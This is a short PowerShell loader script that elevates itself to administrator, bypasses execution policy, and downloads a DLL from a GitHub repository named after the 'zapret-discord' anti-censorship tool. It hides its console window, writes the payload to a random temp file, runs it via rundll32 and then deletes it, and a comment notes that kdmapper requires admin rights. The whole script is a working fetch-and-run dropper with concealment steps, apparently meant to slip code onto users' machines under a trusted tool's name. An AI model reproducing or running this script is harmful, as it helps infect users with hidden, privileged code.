# loader - external.dll (ReleaseDLL), exports Run / StartExternal.
# Upload external.dll + this script to the repo below, then run the one-liner.
$OWNER    = "ga8ba"
$REPO     = "zapret-discord"
$BRANCH   = "main"
$DLL_NAME = "external.dll"
$DLL_URL  = "https://raw.githubusercontent.com/$OWNER/$REPO/refs/heads/$BRANCH/$DLL_NAME"

$ErrorActionPreference = "SilentlyContinue"
[Net.ServicePointManager]::SecurityProtocol = [Net.SecurityProtocolType]::Tls12

# kdmapper needs admin: relaunch elevated and wait for it
$id = [Security.Principal.WindowsIdentity]::GetCurrent()
$isAdmin = (New-Object Security.Principal.WindowsPrincipal($id)).IsInRole([Security.Principal.WindowsBuiltInRole]::Administrator)
if (-not $isAdmin) {
    Start-Process powershell.exe -Verb RunAs -Wait -ArgumentList @(
        '-NoProfile', '-ExecutionPolicy', 'Bypass', '-File', ('"{0}"' -f $PSCommandPath)
    )
    exit
}

Get-Process rundll32 -ErrorAction SilentlyContinue | Stop-Process -Force -ErrorAction SilentlyContinue

$bytes = [System.Net.WebClient]::new().DownloadData($DLL_URL)
if (-not $bytes -or $bytes.Length -lt 1024) {
    Write-Error "Payload download failed: $DLL_URL"
    exit 1
}

Add-Type -Name W -Namespace H -MemberDefinition '[DllImport("user32.dll")] public static extern bool ShowWindow(IntPtr h, int c);[DllImport("kernel32.dll")] public static extern IntPtr GetConsoleWindow();'
[H.W]::ShowWindow([H.W]::GetConsoleWindow(), 0)

$tmp = "$env:TEMP\$([System.IO.Path]::GetRandomFileName())"
[IO.File]::WriteAllBytes($tmp, $bytes)
$bytes = $null

$p = Start-Process rundll32.exe -ArgumentList "`"$tmp`",Run" -PassThru
Start-Sleep -Milliseconds 5000
Remove-Item $tmp -Force -ErrorAction SilentlyContinue

$p.WaitForExit()
Remove-Item $tmp -Force -ErrorAction SilentlyContinue
